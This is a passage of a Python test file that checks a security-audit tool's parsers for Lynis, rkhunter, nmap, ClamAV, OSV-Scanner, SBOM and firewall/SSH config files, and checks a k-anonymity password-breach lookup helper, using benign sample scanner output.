    assert lynis["hardening_index"] == 64 and lynis["warnings"][0]["id"] == "SSH-7408"
    assert lynis["suggestions"][0]["solution"].startswith("Set PASS_MIN_DAYS")
    log = scanners.parse_lynis_log("2026-10-11 Warning: Root can login [test:SSH-7408]\n"
                                   "2026-10-11 Hardening index : [64]\n")
    assert log["hardening_index"] == 64 and log["warnings"][0]["id"] == "SSH-7408"
    rk = scanners.parse_rkhunter("[10:00:01] Warning: The file /usr/bin/lwp-request has been replaced by a script\n"
                                 "         extra detail line\nPossible rootkits: 0\n")
    assert rk["warnings"][0].endswith("extra detail line") and rk["possible_rootkits"] == 0
    assert scanners.parse_rkhunter("You must be the root user to run this program.")["needs_root"]


def test_pwned_k_anonymity_split_and_match():
    full = pwned.sha1_hex("password")
    assert full == "5BAA61E4C9B93F3F0682250B6CF8331B7EE68FD8"
    prefix, suffix = pwned.split_hash(full)
    assert prefix == "5BAA6" and len(suffix) == 35 and prefix + suffix == full
    body = "1E4C9B93F3F0682250B6CF8331B7EE68FD8:9545824\r\n0018A45C4D1DEF81644B54AB7F969B88D65:0\r\n"
    assert pwned.count_in_range(body, suffix) == 9545824
    assert pwned.count_in_range(body, "0" * 35) == 0
    with pytest.raises(ValueError):
        pwned.split_hash("not-a-hash")


# --------------------------------------------------------------------------- #
# Readers
# --------------------------------------------------------------------------- #

def test_readers_detect_and_read(tmp_path):
    cases = {
        "home_nmap.xml": (NMAP_XML, "nmap_xml"),
        "lynis-report.dat": ("lynis_version=3.0.9\nhardening_index=70\nwarning[]=X-1|Bad|-|-|\n", "lynis_report"),
        "scan.log": (CLAM, "clamav_log"),
        "results.sarif": (json.dumps(osvdb.to_sarif(osvdb.parse_osv_scanner(OSV_SCANNER))), "sarif"),
        "bom.cdx.json": (json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.5", "components": []}), "sbom"),
        "report.json": (json.dumps(OSV_SCANNER), "osv_scanner"),
        "sshd_config": ("PermitRootLogin yes\n", "sshd_config"),
        "ruleset.nft": ("table inet filter {\n chain input {\n  type filter hook input priority 0; policy accept;\n"
                        "  tcp dport 22 accept\n }\n}\n", "nftables"),
        "user.rules": ("### tuple ### allow tcp 22 0.0.0.0/0 any 0.0.0.0/0 in\n-A ufw-user-input -p tcp --dport 22 "
                       "-j ACCEPT\n", "ufw_rules"),
        "rkhunter.log": ("[10:00] Warning: Hidden file found: /dev/.blk\nPossible rootkits: 1\n", "rkhunter_log"),
    }
    for name, (text, kind) in cases.items():
        path = tmp_path / name
        assert readers.detect(name, text) == kind, name
        found_kind, findings, _ = readers.read_security_file(path, text)
        assert found_kind == kind and findings, name
    _, nft, _ = readers.read_security_file(tmp_path / "ruleset.nft", cases["ruleset.nft"][0])
    assert nft[0].status == "warning" and "tcp dport 22 accept" in nft[0].evidence
    _, ufw, _ = readers.read_security_file(tmp_path / "user.rules", cases["user.rules"][0])
    assert ufw[0].title == "ufw allow 22/tcp from 0.0.0.0/0" and ufw[0].status == "warning"
    _, rk, _ = readers.read_security_file(tmp_path / "rkhunter.log", cases["rkhunter.log"][0])
    assert rk[0].status == "risk"
    _, osv_findings, _ = readers.read_security_file(tmp_path / "report.json", cases["report.json"][0])
    assert osv_findings[0].fix == "update requests to 2.31.0 or later"
    with pytest.raises(ValueError):
        readers.read_security_file(tmp_path / "notes.txt", "hello")
